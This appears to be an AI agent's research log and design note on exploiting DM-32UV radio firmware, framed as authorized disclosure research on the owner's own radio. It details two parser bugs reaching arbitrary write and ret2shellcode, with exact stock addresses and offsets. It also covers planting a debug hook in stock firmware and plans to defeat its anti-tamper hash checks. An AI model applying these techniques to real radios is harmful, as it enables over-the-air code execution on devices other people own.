dispatcher @0x1064a + SOFTWARE vector table @0x4524c indexed by PSR_VEC-32 (we use per-vector VBR entries).
ISR MODEL NOW MATCHED 1:1 (2026-11-30): implemented the common dispatcher OS_CPU_IntDispatch (VBR routes
vec 32..63 -> it; reads PSR_VEC-32 -> `OS_CPU_ISR_Table[src](src)`, stock @0x1064a/table@0x4524c) + ISR body
runs on the CANONICAL uC/OS-III ISR stack OSCfg_ISRStk (SP = OSCfg_ISRStkBasePtr+OSCfg_ISRStkSize*4 = top;
stock's 0x4b4f0 = top of ITS OSCfg_ISRStk; a private OS_CPU_ExceptStk was removed as not-1:1; hw 56/512B)
+ interrupted-SP scratch (OS_CPU_IntSavedSP, stock @0x18000bcc)
+ OSIntCtxSw that RETURNS to the dispatcher (which restores+rte's). BUG that first hung it: new OSIntCtxSw
returns via `rts` but `jbsr OSTaskSwHook` clobbers r15 -> looped in OSIntCtxSw (PC 0x30019fa, SP 8B into ISR
stack); FIX = push/pop r15 around the body (TrapHandler/dispatcher end in rte so immune). Tick+ping-pong+
OSTimeDly all pass. Note: these are interrupt PLUMBING; the frame+task-stack (what exploits target) were
already identical, so this is architectural completeness, not new exploit surface.
GOTCHAS (all in PORT_NOTES.md): [SUPERSEDED trap note — OSCtxSw is now a function, no trap] `trap 0`=exc vec **16** & is **4 bytes**; QEMU sets EPC=trap-instr addr so the
trap handler must **+4 the saved PC** (tick ISR must NOT); PIC needs an explicit **EOI write PIC_COW1@0x17000010
bit2** on top of the timer EOI (rte doesn't end PIC service); build with **`-fcommon`** (OS_EXT tentative defs);
UART poll **TEMT** not THRE. **OS_TCB:** StkPtr@0x00 MATCHES stock (the exploit-critical field); NamePtr@0x0C here
vs stock 0x34 (uC/OS-III version/field-order diff, documented not faked).

OPEN25 EXPLOIT HARNESS PORTED (2026-11-30): full Open25-style bug harness now on this uC/OS-III base, in
ucos3_playground/src/dmr/ (RX/TX shimmed so parsers can't tell they're in QEMU). bug#1 aprs.c addAprsRecord
(80B sink, buffer->r15 = 88 testbed / 116 stock), bug#2 reasm.c (uncapped counter@+0x384, 810B self-hijack).
cds_task dispatch, defcb.c deferred-callback sink (stock fn-ptr 0x3e174 / drain 0x03032aa0). DEMONSTRATED &
verified in QEMU: bug#2 self-hijack->arb-write; ret2func (Pwned2->TX); **ret2shellcode** (shellcode.S 6B
assembled payload planted via bug#2 arb-write + fn-ptr repoint -> executes, writes 0x5c marker = full ACRE,
leans on proven no-NX AppExecProbe=0xAB); bug#1 wild-return -> crash oracle EPC=0x5b5a5958.
QEMU ACCURACY FIX (committed d91ec46 in the qemu clone; patch in ucos3_playground/qemu_patches/): CSKY had NO
do_transaction_failed -> wild fetches silently dropped; added csky_cpu_do_transaction_failed raising
EXCP_CSKY_DATA_ABORT(vec2) w/ EPC=faulting addr -> oracle now fires for any wild PC.
DEBUGLINK CMD CHANNEL (src/dmr/dbglink.c + host/dbglink.py): request-driven binary protocol over UART
(A5 5A req / 5A A5 resp, checksummed, resync-safe vs ASCII log) = the uC/OS re-homing of Open25's
debuglink_cmd_playground@0x03037e40. Cmds PING/PEEK/POKE/INJECT_APRS/INJECT_DMR/READ_CRASH/READ_TX/
REASM_STATE/REASM_ARBWRITE/REASM_RESET. `make run-dbglink` (DBGLINK=1 build) exposes UART on tcp::7420;
host tool is transport-agnostic (DbgLink.tcp / .serial --dev for the real digirig, SAME firmware side).
Verified end-to-end: ping->UCOS-DBG1, 37 DMR frags->counter 0xdeadbf05, arbwrite PWND readback OK, bug#1->
oracle->channel dead=hard lock. REAL-RADIO PATH (ucos3_playground/PORT_TO_HARDWARE.md): app.bin ALREADY
carries byte-identical stock flash header (DH_FLAG 0x0c646874/entry 0x03001000/magic 0x0f647874); CPU/boot/
vectors/ctxsw/allocator/both-bugs/debug all already match stock. ONLY real blocker = BSP clock/PLL + flash-
controller init (not yet reversed); RF modem glue + flash signature packaging also open; recovery pins 43/51
@0x030017d0; TX must stay gated. DO NOT flash unattended. Commits 338bb3e/5f7228d/b1df036 pushed.
CLOCK/FLASH RE RESOLVED (2026-11-30, commit 5de2986): disassembled stock GD25080ETIG.BIN (XIP 0x03000000)
-> the "clock/PLL+flash-ctrl init is the primary port blocker" was WRONG. The firmware NEVER programs
clock/PLL/flash-XIP: _start@0x03001000 = only PSR/SP/VBR + .data copy + .bss zero + call main (our
startup.S already 1:1); whole 1MB image has only 4 refs to 0x11000xxx system/clock region (none early,
all late/modem e.g. 0x11000426=LAYER2), NO PLL cluster; 28 SSI 0x04000000 refs all in the high-addr
runtime codeplug driver (0x3071000+) NOT XIP setup. => CK803S BOOT ROM sets XIP+base clock before jumping
to the flash entry; our image (same DH_FLAG header/0x03001000 entry) inherits it identically = NOT a
blocker. Implemented what the firmware DOES do early in BSP_HwInit() (bsp.c #ifdef HW, `make HW=1`): UART0
baud DLAB program (115200 8N1 FIFO, divisor 46 from BSP_PCLK_HZ=84MHz; host --baud 115200) + boot GPIO
power-hold (bank-B bits 0/1 output+low, recovery pins 43/51 left as inputs). startup.S UNCHANGED. All 4
flag combos (default/DBGLINK/HW/both) build warning-clean, DH_FLAG header preserved, QEMU regression
passes. First-hw-boot now gated only on ATTENDED checks: GPIO power-hold polarity (active-low unconfirmed)
+ flash signature/CRC check; plus modem RX/TX glue (code, needs hw to test). stock fw @ emu/fw/GD25080ETIG.BIN
(from firmware_analysis/DM-32_flash_dump.zip); disasm via csky-elf-objdump -b binary -m csky -M v2 --adjust-vma=0x03000000.
MODEM/CLOCK RE (2026-11-30, commit ea8668d): CORRECTED the clock claim — the firmware DOES program the PLL
(my "boot-ROM only" was WRONG). Clock init = copied-to-IRAM routine @VMA 0x12480 (flash 0x30043c8); hid
from literal scan because it builds base by shift `movi r3,0x88; lsli r3,r3,21` = 0x11000000. Reversed seq
(clock-mgr @0x11000000): +0x30=4; +0x10=(read&0xff000000)|maskA; +0x24|=bit1(bseti)+0x28; +0x04=config then
BUSY-WAIT PLL-lock bit30 then clear bits2,3; +0x2c=0xffffffff(gate enable-all); +0x3c&=~3. st.w writes
decode clean; 2 masks (+0x10,+0x04) need clean Ghidra decode -> DOCUMENTED not coded (untestable here).
Serial tooling runs on boot-ROM clock without it. MODEM API (base 0x11000000, LAYER2 @+0x400; verified vs
HR_C7000-DM32.svd + qemu dm32_sysreg.c): TX key IMPLEMENTED = BSP_ModemTxKey() writes LAYER2_TXRX_CTRL
0x11000408=0x40 (TX-originate), gated by HW_TX_ENABLE (Makefile HW_TX=1); verified codegen movih0x1100;
bseti10->0x11000400; st.w0x40,(,0x8). CONTROL+0x400 bit1 tx_master, SLOTON+0x404 bit0 0->1, STATUS+0x41c
slot 0..287, IRQ=PIC src30, stock ISR@0x2c42c clears via INTERP. RX: producers located — APRS decoder
0x305c000-0x305e400 (susp 0x305e10c) writes staging 0x3ed78(len@0,data@0x3ed7a)->addAprsRecord@0x3062e88
(gate [0x3e08c+0x11]); DMR frag feeder 0x301e000-0x301f000 -> reassembler 0x3bfd4; trigger=modem IRQ src30.
REMAINING RX item (honest): the exact OS pend/post primitive backing RxShim_Pend (the cds-task pend) — not
yet traced (cds TCB ~0x3a284 has no literal xref; needs a multi-hop trace of the cds task body). TX shim
wired on HW build (tx_shim.c #ifdef HW). Builds: 6 combos all warning-clean, QEMU regression passes.
FIDELITY AUDIT (2026-11-30, commit 49202f9, ucos3_playground/FIDELITY_AUDIT.md): 1:1 diff of port vs stock
binary. VULN PRIMITIVES faithful; GAPS = surrounding state machines the port skips. bug#1 real addAprsRecord
0x03061fdc is a RECORD-ARRAY manager: count<=50 check, N x 80B slots + index loop (mult by 80), pre-copy
state-zero+helper call, post-copy 8B memcpy to sp+88 -- around the one vulnerable memcpy(sp+16,src,staged_len)
the port models; saved r15 @sp+116 stock / 88 testbed. bug#2 real reassembler 0x03024fd8 has a full state
machine: new-seq detect (0x3c370+6 vs 0x33a40+5), per-seq gates (0x3bc04/0x3c37c), flags 0x3bfd4+1 & +0xb
SELECT accumulation-vs-direct-offset, fragment-receive into sp+32, received-bitmap +0x388, completion/delivery
path; port calls both copy paths directly (reaches OOB unconditionally) + collapses the seq globals into the
one 0x3bfd4 struct. defcb drain 0x03032aa0: TWO slots (pools 0x3032b68/0x3032b6c) under a LOCK, clear
call-THEN-clear; port=1 slot,no lock,clear-then-call. APRS gate = a BIT of [0x3e08c+0x11] (port=bool). Still
open: memcpy@0x2b338 byte-vs-word, RX pend/post primitive, TX originate seq, 2 PLL masks. Priority to raise
fidelity: (1) reasm state machine/bitmap/completion (2) addAprsRecord record-array+count (3) defcb 2nd slot+lock.
GAPS 1-3 CLOSED (2026-11-30, commit 8ff95a2): reasm now has Reasm_Dispatch() modeling 0x03024fd8 end-to-end
(new-seq detect, per-seq gate, path_sel accum-vs-direct-offset, OOB copy, bitmap +0x388, Reasm_Complete);
cds_task calls it; reasm.h exposes active@+0x01 & path_sel@+0x0b at stock offsets; seq globals = module
statics. addAprsRecord now record-array manager: g_aprs_records[50][80]+g_aprs_count, count<=50 gate, count*80
slot store (bounded store folded ABOVE the unbounded vuln copy to keep oracle deterministic; post-copy 8B
documented not placed). defcb: g_defcb.slot[2], Defcb_Drain holds OSSchedLock across callbacks + clears
call-THEN-clear; demos target slot[0]. SIDE EFFECT: addAprsRecord's extra locals grew the frame -> testbed
buffer->saved-r15 offset 88->96, bug#1 oracle EPC now 0x63626160 (was 0x5b5a5958); stock still 116. All 6
build combos warning-clean; both scripted + dbglink-interactive paths verified (counter 0xdeadbf05, PWND
arb-write, ret2func/ret2shellcode, bug#1 oracle). STILL OPEN (#4-6): exact APRS gate bit [0x3e08c+0x11],
RX OS pend/post primitive, memcpy@0x2b338 byte-vs-word.
GAPS #4/#6 CLOSED + #5 PARTIAL (2026-11-30, commit 4c666b8): #4 gate decoded EXACTLY @0x3062e74:
`ld.b *(0x3e08c+0x11); andi r3,r3,4; zextb; bnez->return` => bit2(0x04) SET = SKIP record (suppress-APRS-
store); confirmed by assembling e4632004=`andi r3,r3,4`; aprs.c now g_aprs_cfg + APRS_CFG_SUPPRESS=0x04
skip-when-set (was bool w/ opposite sense). #6 memcpy: both vuln-copy bsr's decode to 0x0002b338 (bsr=
0xE0000000|disp, tgt=pc+disp*2, verified vs assembled ref); copies exact byte count so byte-vs-word doesn't
change overflow -> hmem.c byte copy faithful to contract. #5 RX primitive PARTIAL: traced call graph --
reassembler 0x03024fd8 <- ONLY 0x03027c18 (per-burst wrapper) <- 3 sites 0x0302835e/96/d2 (burst
dispatcher); addAprsRecord <- 0x03062e88 (classify); exact OS pend object NOT recoverable from objdump
(needs Ghidra or dynamic stack-walk on running stock) -> OS_SEM ring stays a faithful abstraction, left as
the ONE open item, not guessed. bsr decode helper + method in scratchpad. All builds clean, full chain
re-verified. Useful RE technique: assemble a known insn with csky-elf-as to learn an opcode encoding, then
decode the stock bytes (used for bsr target + andi mask).
GAP #5 RESOLVED (2026-11-30, commit fe77e63): identified the DMR RX task + frame source. Static call-graph
walk (all bsr edges, enclosing=max entry<=addr) hit a JUMP-TABLE dispatcher at 0x0302351c (reached
indirectly, not bsr) that objdump can't follow; stock doesn't reach RTOS steady-state in QEMU (no live
stack-walk); Ghidra not installed. SIDESTEPPED via OSTaskCreate: found task name string "task cds"
@0x030ae6b4 -> its ONLY literal ref @0x0301d1f0 -> the OSTaskCreate call @0x0301d1d8 loads r0=&TCB 0x3a298,
r1=name, r2=ENTRY 0x0300e49c. So DMR data task "cds" body = 0x0300e49c, TCB 0x3a298. Consumer chain (bsr):
cds -> burst dispatcher 0x0302819c -> 0x03027c18 (per-burst wrapper) -> reassembler 0x03024fd8 (bug#2); APRS
-> classify 0x03062e88 -> addAprsRecord (bug#1). FRAME SOURCE = HR-C7000 RXBUF MMIO 0x160004b0 (reader fn
~0x0300d46c; pool refs 0x0300d46c/0x0300d470), on modem IRQ PIC source 30 -- NOT a plain inter-task queue.
So RxShim_Pend maps to the cds task's RXBUF read (modem-driver path); OS_SEM ring = testbed stand-in.
Residual micro-detail: cds blocks-on-sem-from-modem-ISR vs OSTimeDly-polls-RXBUF (unverified). ALL 6
fidelity gaps now closed/resolved. KEY RE TECHNIQUE: when the call graph is jump-table-obscured, find a task
by its name string -> OSTaskCreate call site -> entry-fn literal (r2 arg). cg.py (all-bsr-edges call graph)
in scratchpad/fwre.
RX PRIMITIVE NAILED DYNAMICALLY (2026-11-30, commit f58dda8): the cds DMR task BLOCKS on OSFlagPend, NOT
OSTimeDly-polling. BIG ENABLER: the STOCK FIRMWARE *DOES* BOOT on the full `-M dm32` QEMU model (it does NOT
on `virt` -- which is why emu/run_harness.sh + replay_bug2 entered functions directly and said "no boot").
Recipe: qemu-system-cskyv2 -M dm32 -cpu ck803 -kernel GD25080ETIG.BIN -S -gdb tcp::PORT ; DIRECT physical
addressing (no sseg offset) on dm32; break at cds entry 0x0300e49c -> hit (RTOS fully boots, OSStart runs,
cds created). Live RTOS reads: cds loop obj r5=0x3a270; LIVE read *(0x3a270)=0x47414c46="FLAG"
(OS_OBJ_TYPE_FLAG), name@+4="event". => cds OSFlagPend's the "event" flag group. cds TCB @0x3a298: NamePtr
@+0x20->"task cds", entry@+0x28->0x0300e49c, TICK-WHEEL LINKS @+0x10..0x1c ALL ZERO => not time-delaying =>
not polling. Steady-state PC sampling idles at 0x000169d4 (idle task), never in cds loop => blocking pend
confirmed. RX flow: decoded frame -> HR-C7000 RXBUF 0x160004b0 -> modem path OSFlagPost's "event" -> cds
wakes, reads via copy routine 0x0300d41c, dispatches header-handler 0x030249d4 / reassembler 0x03024fd8
(bug#2) / APRS classify 0x03062e88 (bug#1). So RxShim_Pend = OSFlagPend("event"); OS_SEM ring = equiv.
KEY DYNAMIC TECHNIQUE: boot stock on -M dm32 + gdbstub, read LIVE OS object type magic (4-char: FLAG/SEM /
Q   /MUTX) to identify the primitive (magics are 0 in the flash image, only set at create). probe*.py RSP
clients in scratchpad/fwre (PCREG=72, direct phys addrs). ALL 6 fidelity gaps now fully closed/verified.
HR-C7000 BASEBAND MEMORY MAP INTEGRATED 1:1 (2026-11-30, commits d3a44d0/a92b9ec): the exploit mucks with
raw memory so the baseband layout IS part of it. Added src/dmr/hrc7000.h/.c = HR-C7000 physical map (from
emu/hrc7000_map.py + qemu dm32_sysreg/dm32_dmrram): 0x11000000 modem CONTROL (LAYER2@+0x400), 0x16000000
modem BUFFER RAM (TX RAM 0x0000-0x04af, RX RAM 0x04b0-0x095f decoded bursts + RECV_INFO@+0x30=0x160004e0,
ctrl 0x900, TX FIFO 0x980, codec 0x9c0), 0x18000000 AHB SRAM. QEMU -M dm32 BACKS all (dmrram retains
writes -> modem-write/fw-read round-trips). Hrc_RxDeposit/Hrc_RxConsume model stock 0x0300d3ec/0x0300d41c;
Hrc_TxFill fills TX RAM+FIFO. rx_shim.c NOW uses OSFlagPend on "event" group + routes bursts through real RX
RAM 0x160004b0 (cds higher-prio=1-burst-at-a-time flow control). PINNED exploit structs at stock addrs via
bsp/dm32.ld NOLOAD sections: g_cds_reasm@0x3bfd4, g_defcb@0x3e174, g_aprs_stage@0x3ed78, g_radio_cfg@0x3e08c
(APRS gate @+0x11=0x3e09d), g_rx_evt "event"@0x3a270. VERIFIED LIVE: testbed 0x3a270="FLAG" (matches stock
exactly), dbglink PEEK 0x160004b0 shows injected burst physically in RX RAM. All 4 build combos clean, full
chain fires through baseband path (self-hijack now at pinned 0x3bfd4). STRAGGLERS (FIDELITY_AUDIT.md
addendum): addAprsRecord overflow dist ~100 testbed vs 116 stock (reduced frame, real 116 known & documented
not forced); cds TCB 0x3a298 not pinned; RX flag bit assignment + RECV_INFO datasheet layout not reproduced;
modem ctrl beyond LAYER2 (FM_PTT/SCRAMBLE/DAC) + 0x18000000 PCM unused (off bug path); clock PLL masks
documented not coded. These are all 1:1 for the DMR-data bug path.
FULL-MODEL PASS + FLASHING (2026-11-30, commits a82b7e2/c82ddbc/0a00cfb): (1) addAprsRecord now a FULL 1:1
model in ASM (src/dmr/aprs_vuln.S): stock frame push r4-r11,r15; subi sp,100; buf@sp+16 -> saved-r15@sp+132
= EXACTLY 116 (verified EPC=0x77767574); C helper Aprs_RecordStore does count<=50+slot store; pop r4-r11,r15
returns into overflowed r15. (2) cds TCB PINNED @0x3a298 (.stock_cdstcb); _Static_assert OS_FLAG_GRP<=0x28
so event grp@0x3a270 + TCB@0x3a298 coexist (both nm-verified). (3) MODEM CONTROL full 0x11000000 map in
hrc7000.h (SOFT_RSTN/CLK_MGR/IO_DIPLEX=PTT/LINEOUT=DAC/WORK_MODE/INTERP_CLEAR/LAYER2); BSP_ModemTxKey now
FULL TX-originate seq (WORK_MODE DMR->diplexer TX->tx_master->SLOTON edge->TXRX_CTRL 0x40->INTERP clear),
HW_TX_ENABLE-gated. (4) CLOCK/PLL INIT coded 1:1 (BSP_ClockInit): CAPTURED LIVE from stock 0x12480 by
single-stepping on -M dm32: 0x11000030=4, 0x11000010=(read&0xff000000)|0x40712, 0x11000028=0x70006,
0x11000024|=2, 0x11000004|=3+lock-wait bit30, 0x1100002c=0xffffffff, 0x1100003c&=~3. (was the undecoded
masks.) FLASHER CORRECTION (I was WRONG to say none exists): the flasher EXISTS + used many times =
open25/build/upstream/tools/dm32_migrate.py flash --image (writes RadioFoundry image THROUGH the Baofeng
bootloader, bootloader intact=recovery) + rfoundry_debug.py reboot --rom-dfu (bootloader jump over serial) +
web Flasher v3 (kd8zmm.com). BLOCKER to flashing our port: FORMAT — serial route writes RadioFoundry app
layout (raw from XIP 0x0300c000 + codec), NOT our stock-layout (0x03001000). TO FLASH: relink port to
0x0300c000 (RAM-pinned structs unaffected) + match board dm32 entry format, then dm32_migrate flash
--stock-image. NOT yet done. Boot-test image ucos_port_HW_DBGLINK.bin (gitignored, sent to user). HW build
now has clock+UART+GPIO+modem so it's HW-boot-ready modulo the relink.
RELINK DONE + BOOT-VERIFIED (2026-11-30, commit e37ac7e): bsp/dm32_rfoundry.ld = RadioFoundry app layout
(FLASH origin 0x0300C000, NO DH_FLAG header, _start first, RAM capped <0x43A00 codec window, stock-pinned RAM
structs unchanged). Makefile RFOUNDRY=1. Output ucos_port_rfoundry.bin (22784B, sha256
d8cbb94256bc787c514bea444cf20d1dacce02d746de847b08a549e3934167b0). VERIFIED boots on QEMU via Baofeng-boot-
style entry (loader at 0x0300C000 + gdb set PC=0x0300C000): dbglink ping->UCOS-DBG1, peek 0x3a270->FLAG.
RadioFoundry app format: entry=0x0300C000 raw code (no header; bootloader jumps to first byte; boards/dm32/
memory.ld APP_BASE=0x0300C000, bootloader 0x03000000-0x0300C000 never written=recovery). FLASH TOOL =
python3 -m rfoundry (from open25/build/upstream/tools/rfoundry; NOT installed system-wide). flash needs the
.bin + a .json manifest (rfoundry-release/1: board dm32, size/sha256, ranges=[{0x0300C000,size}], dm32
sectors+codec from rfoundry/boards.py). RECIPE: python3 -m rfoundry flash ucos_port_rfoundry.bin --board dm32
--route auto --codec keep --stock <GD25080ETIG.BIN> --port /dev/cu.usbserial-83120 --dry-run (then -y, drop
--dry-run). --dry-run touches nothing (prints erase/write sectors, verify() refuses unsafe). RADIOS: 83120=
Open25 (flash target), 83420=stock. NOT yet flashed -- awaiting go on dry-run-then-write vs user flashes.
Codec not needed (data-bug port -> "FM only" is fine). CORRECTED my earlier wrong "no flasher" claim.
*** RUNS ON THE REAL RADIO (2026-11-30, commit b486574) *** flashed onto the Open25 DM-32 (83120) via
rfoundry: dbglink ping over /dev/cu.usbserial-83120 @115200 -> UCOS-DBG1; peek 0x3a270 -> "FLAG"; reasm-state
+ peek 0x3bfd4 return live data. The uC/OS exploit port BOOTS + runs on physical silicon, serial-controllable,
bug structs at their stock addresses. THREE source-driven fixes (from the working Open25 source, exploit model
kept 1:1): (1) CLOCK: Open25 crt0.S runs "with whatever the bootloader left", system.c=hrc_clock_restore_loader
-> NEVER re-inits PLL; my BSP_ClockInit re-programmed it + spun on the lock bit forever -> SKIP on RFOUNDRY
build (-DRFOUNDRY), inherit loader 84MHz. (2) UART BUSY-SAFE (the deaf-link bug, uart_format.h/gotchas.md 2.8):
DW apb UART DROPS LCR/divisor writes while busy, loader leaves it busy at hand-off -> plain baud write dropped,
DLL/DLH land in THR/IER -> "deaf until power cycle". Fix: Open25 busy-safe format loop (drain RX, write
LCR=DLAB+readback/retry, verify divisor, 8N1+FIFOs FCR=0x67). (3) UART TX: bounded TEMT spin (TX_SPIN). FLASH
WORKFLOW: dm32 host UART = UART0 0x14030000 (HRC_HOST_UART=0 default; confirmed in built elf movih 0x1403);
rfoundry flash --route bootloader --codec merge --stock GD25080ETIG.BIN (=DM32.01.01.032), update mode = off +
hold PTT+SK1 + on; stub route (RadioFoundry running) is faster (changed sectors only) but our port != RF so
needs bootloader route (974KB, erases app+codec, bootloader 0x03000000-0x0300BFFF untouched=recovery). Clean
power-cycle brings up UART (not busy); busy-safe fix makes it robust across update-mode restarts (committed,
NOT yet flashed -- running image is the clock-fix-only one adb27b6 is the busy-safe build). NEXT: LCD output
(Open25 boards/dm32/display_dm32.c: 240x320 ST7789 on i8080 LCDC, lcdc_init+st7789_init, backlight GPIO0x0F/PWM0).
Related: [[dm32-stock-crash-bladerf-setup]] [[dm32-ota-rx-test]] [[harvard-overflow-impact]]
[[dm32-exploit-primitives]] [[open25-dm32-playground]] [[dm32-instrumented-testbed]].


---

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md"></a>
## Firmware/modded_stock_debuglink/STOCK_DEBUGLINK_PATCH.md

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--patching-the-stock-firmware-to-add-a-debuglink--tiny-debugger--feasibility--design"></a>
### Patching the STOCK firmware to add a debuglink / tiny debugger — feasibility + design

Authorized coordinated-disclosure research on the owner's own DM-32UV. The intent (owner's request):
patch the **real stock binary** (`emu/fw/GD25080ETIG.BIN`, 1 MB XIP @ 0x03000000) to inject a tiny
peek/poke/ping debuglink + function-hijack a periodic stock routine to service it, then flash it to the
real radio — so every exploit primitive fires on the **genuine firmware** with the memory oracle the stock
never had (eliminates all testbed-vs-stock fidelity questions). 2026-11-30.

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--verdict-feasible-all-four-load-bearing-facts-confirmed-against-the-real-image--qemu-runtime"></a>
#### Verdict: FEASIBLE. All four load-bearing facts confirmed against the real image + QEMU runtime.

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--1-free-flash-for-the-handler--confirmed"></a>
##### 1. Free flash for the handler — CONFIRMED
- **126,848 B of 0xFF at XIP 0x030e1080** (flash off 0xe1080). The handler needs < 1 KB.
- It sits *above* the boot-stub's IRAM copy source (LOAD_SRC 0x030c07d8, copies 0x1f02c B → ends
  ~0x030df804), so it is genuinely unused and XIP-executable.
- Smaller runs also exist (0x0049a6 26 KB/0x00, 0x00b110 3.8 KB/0xFF, …) if a second stub is wanted.

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--2-uart0-is-almost-certainly-free-for-the-debuglink--confirmed-pending-runtime"></a>
##### 2. UART0 is (almost certainly) free for the debuglink — CONFIRMED-PENDING-RUNTIME
- UART0 @ **0x14030000** (DesignWare APB, same core the testbed dbglink + `flash_self.py` already use on
  the real cable): THR/RBR +0x00, **LSR +0x14** (DR=0x01 rx-ready, TEMT=0x40 tx-ready), LCR +0x0C (DLAB
  bit7), DLL +0x00 / DLH +0x04, FCR +0x08.
- The stock app makes **~zero literal-pool references to 0x14030000** (raw-scanned the image: only 5
  `0x14xx0000` base words exist in the whole app, none is UART0) and emits **no firmware text** on UART0
  at idle. → UART0 appears unclaimed by the stock → the debuglink can **own it outright**, no contention
  with the stock's CPS (CPS likely rides native USB-CDC, not UART0). *Confirm with a runtime read/write
  watch during the build.*
- Polled, no interrupt needed (matches the testbed: poll LSR DR, read RBR, write THR on TEMT).

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--3-hook-point--found-empirically-qemu-pc-sampling--single-step"></a>
##### 3. Hook point — FOUND EMPIRICALLY (QEMU PC-sampling + single-step)
- Booted the real stock in QEMU `-M dm32 -cpu ck803`; at steady state **46/60 PC samples** fall in the
  system idle/main loop in **IRAM 0x1018c–0x101a0** (~77 % residency), which **repeatedly calls flash fn
  `0x0306c12c`** (18 % of samples) — ground-truth via single-step trace, not disassembly guesswork.
- **Hook candidate = flash function entry `0x0306c12c`**: prologue `push {…,r15}` (= halfword `0x14d1`),
  called from `0x1024e` (a `jsri`). Flash-resident → patch the image directly, no IRAM-copy indirection.
- `0x3c78 = rts` confirmed; the idle leaf fns at 0x1018c / 0x1019c end in it.

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--4-validation-oracle--working-qemu-gdb-zero-risk-to-the-radio"></a>
##### 4. Validation oracle — WORKING (QEMU gdb), zero risk to the radio
- QEMU `-M dm32` gdb stub (`-gdb tcp::1237`) halts with `?` (NOT raw 0x03), `p48` = PC, `m/M` read/write.
  **Quirk:** `?` only halts a target free-running since boot; after an explicit `c` the stub ignores `?`.
  Robust driver = **reconnect per sample** (`?` halt → `D` detach-resume → close), or single-step with `s`.
- **Single-step = ground-truth disassembler** → solves the objdump C-SKY linear-sweep *parity* problem
  (the thing that stalled the drain-caller RE). The CPU reports exact instruction boundaries + bytes.
- So a patched image can be **fully validated in QEMU** (boots to the normal screen; debuglink answers over
  UART) before any real-radio flash.

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--design"></a>
#### Design
**Handler** (~300–600 B C-SKY) at 0x030e1080: non-blocking poll — if `(LSR & DR)==0` return immediately;
else read RBR, run the testbed dbglink framing (A5 5A | cmd | addr | len | data | cksum) for ping / peek /
poke, reply on THR. Reuse `ucos3_playground/src/dmr/dbglink.c` logic + `host/dbglink.py` unchanged.

**Detour** at fn entry 0x0306c12c: overwrite with a 4-byte branch → small stub in free flash →
`{ save all regs; bl handler_poll; restore all regs; execute the displaced prologue insns; branch to
0x0306c132 }`. Displaced insns (`push 0x14d1` @c12c + the 4-byte insn @c12e) must be verified
**non-PC-relative** with the step oracle before committing (else pick a different entry or widen the stub).
Distance 0x030e1080-0x0306c12c ≈ 475 KB — within `bsr`/`br32` 26-bit reach.

**Flash route:** update mode (`dm32_migrate.py flash`) or `stubtool.py --rfoundry-enter`. **Bootloader
0x03000000–0x0300BFFF stays untouched** = recovery path intact (battery-pull → PTT+SK1 → re-flash). The
QEMU-only hwbind patch (flash 0xB10C) is **NEVER** written to a real radio.

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--validation-plan-all-qemu-no-radio"></a>
#### Validation plan (all QEMU, no radio)
1. Build patched `boot.bin` (handler @0xe1080 + detour @0x6c12c).
2. Boot `-M dm32`; confirm normal screen (GRAMDUMP nonblack ≈ 12537, same as stock).
3. `-serial tcp::PORT,server,nowait`; connect `dbglink.py`; verify **ping**, **peek** (read a known RAM
   value, cross-check against gdb `m`), **poke**.
4. Only after QEMU-green → flash a real radio (owner present for the first patched-stock flash).

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--open-items-before-building"></a>
#### Open items before building
- Runtime confirm UART0 is idle in the stock (read/write watch).
- Step-decode the displaced prologue @0x0306c12e; confirm not PC-relative.
- Baud: reuse the loader's UART config if already set at hand-off, else init LCR/DLL (divisor 46 @ 84 MHz).

<a id="doc-firmware-modded-stock-debuglink-stock-debuglink-patch-md--build--qemu-test-results-2026-11-30--handler-works-blocked-by-stock-anti-tamper"></a>
#### BUILD + QEMU-TEST RESULTS (2026-11-30) — handler works; blocked by stock anti-tamper

**Built and verified:**
- Handler + trampoline (`scratchpad/stockdbg/`): `handler.c` (streaming ping/peek/poke, no static buffers),
  `tramp.S` (saves r0-r3/r15, `bsr hook`, restores, `movih/ori r13=0x0306c12c; jmp r13`). Linked at
  0x030e1080 → `blob.bin` 681 B. Disassembly verified; trampoline preserves args + return correctly.
- Injection mechanism VALIDATED: `compose_patched.py` writes the blob to free flash 0x0e1080, retargets the
  idle-loop `bsr` @0x1024e (flash 0xc0a26) `82 e1 6f df` → `86 e1 19 87` (bsr → 0x030e1080, decodes back
  exactly), and this flows into the IRAM copy (iram 0x24e). All offsets cross-checked.

**BLOCKER — the stock firmware has a pervasive, multi-layer SELF-INTEGRITY / ANTI-TAMPER system:**
- ANY single-byte change to the app region (confirmed with a 1-bit flip at 0x96246, and with the blob alone)
  makes the app **dead-spin at a `br .` panic** (e.g. 0x169d4) with a blank screen — it never reaches the
  normal UI. It computes a hash over the app and halts on mismatch (a 128-bit digest was seen on the stack:
  `5a46b399 f6ce9896 f3b5bca9 c0222cc3`).
- Mapped it with a branch scanner over the IRAM image: **19 `br .` panic spins** (0x101b4, 0x14180, 0x14188,
  0x14208, 0x14694, 0x15daa/dc0/dd6, 0x16184, 0x16520, 0x165a8, 0x1673e, 0x169d4, 0x16c78, 0x16c9e, 0x16ca0,
  0x1a360, 0x1a3ea, 0x29b62) and ~12 branches into them, incl. a dispatch cluster of interleaved
  `bsr panic; br; …` at 0x16c7a–0x16c98 and an early check (3× `bsr 0x101b4` at 0x101cc/0x102a2/0x10316).
- Neutralizing the panic *branches* one-by-one is whack-a-mole: NOPing the first → a 2nd spin (0x16184);
  NOPing all 12 → a further spin (0x16c9e). The control flow around the checks is intricate (not simple
  skip-on-pass), so blindly NOPing does not yield a clean boot.

**The robust fix (the clean path): make the checks genuinely PASS, not kill the panics.** Options:
- **A (recommended): recompute + rewrite the stored hashes** for the patched image. Needs: the hash algo,
  each check's covered byte-range, and where each expected digest is stored. Then the debuglink patch passes
  every check with no anti-tamper code touched. Most robust; also the real-radio-safe path.
- **B: find + neutralize the common hash-COMPARE primitive** (one patch if the checks share it).
